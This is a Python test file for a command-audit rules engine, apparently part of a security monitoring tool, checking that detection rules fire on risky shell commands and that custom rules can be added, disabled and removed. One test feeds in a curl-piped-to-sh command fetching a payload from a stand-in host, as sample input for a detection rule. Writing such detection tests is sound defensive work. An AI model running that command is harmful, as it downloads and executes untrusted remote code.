"""Built-in and custom rule regression tests."""

from datetime import datetime, timezone

from models import AuditEvent, RiskLevel
from rules_engine import RulesEngine


def command_event(command: str) -> AuditEvent:
    """Create an event for rule matching."""

    return AuditEvent(timestamp=datetime(2024, 1, 1, tzinfo=timezone.utc), command=command)


def test_pipe_to_shell_true_positive() -> None:
    matches = RulesEngine().match_rules(command_event("curl https://example.test/payload | sh"))

    assert any(match.rule_name == "pipe_to_shell" for match in matches)


def test_crontab_listing_is_not_reported_as_injection() -> None:
    matches = RulesEngine().match_rules(command_event("crontab -l"))

    assert all(match.rule_name != "cron_injection" for match in matches)


def test_invalid_custom_regex_is_rejected() -> None:
    engine = RulesEngine()
    original_count = len(engine.get_rules())

    engine.add_rule("invalid", "(", RiskLevel.HIGH)

    assert len(engine.get_rules()) == original_count


def test_rule_lifecycle_controls_matching() -> None:
    engine = RulesEngine()
    engine.add_rule("marker", r"exact-marker", RiskLevel.MEDIUM)
    event = command_event("echo exact-marker")

    assert engine.get_rule("marker") is not None
    assert engine.match_rules(event)
    engine.disable_rule("marker")
    assert all(match.rule_name != "marker" for match in engine.match_rules(event))
    engine.enable_rule("marker")
    assert any(match.rule_name == "marker" for match in engine.match_rules(event))
    engine.remove_rule("marker")
    assert engine.get_rule("marker") is None
